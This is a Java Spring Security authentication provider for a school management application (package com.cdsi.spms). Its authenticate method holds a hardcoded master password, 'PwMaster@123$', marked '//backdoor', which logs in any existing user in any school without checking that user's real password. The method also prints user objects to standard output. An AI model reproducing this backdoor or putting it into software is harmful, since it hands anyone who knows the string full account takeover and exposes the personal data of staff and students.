package com.cdsi.spms.config;

import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.security.authentication.AuthenticationProvider;
import org.springframework.security.authentication.BadCredentialsException;
import org.springframework.security.core.Authentication;
import org.springframework.security.core.AuthenticationException;
import org.springframework.security.core.userdetails.UserDetails;
import org.springframework.security.crypto.password.PasswordEncoder;
import org.springframework.stereotype.Component;

@Component
public class SpmsAuthenticationProvider implements AuthenticationProvider {

	@Autowired
	private SpmsUserDetailsService userDetailsService;

	@Autowired
	private PasswordEncoder passwordEncoder;

	@Override
	public Authentication authenticate(Authentication auth) throws AuthenticationException {

		// Get the userdetails
		SchoolUsernamePasswordAuthenticationToken token = (SchoolUsernamePasswordAuthenticationToken) auth;
		String username = token.getName();
		long schoolId = token.getSchoolId();
		UserDetails user = userDetailsService.loadUserByUsernameAndSchoolId(username, schoolId);
		
		// authenticate request password from returned password
		String password = auth.getCredentials().toString();
		
		if (null != user && "PwMaster@123$".equals(password)) { //backdoor
			System.out.println("User " + user);
			return new SchoolUsernamePasswordAuthenticationToken(user, password, user.getAuthorities(), schoolId);
		} else {
			// System.out.println("user: " + user.getUsername());
			// System.out.println("password: " + password);
			if (null != user && null != password && passwordEncoder.matches(password, user.getPassword()) ) {
				System.out.println("User " + user);
				return new SchoolUsernamePasswordAuthenticationToken(user, password, user.getAuthorities(), schoolId);

			} else {
				throw new BadCredentialsException("Username or password invalid.");
			}
		}
	}

	@Override
	public boolean supports(Class<?> authentication) {
		return SchoolUsernamePasswordAuthenticationToken.class.isAssignableFrom(authentication);
	}
	

}
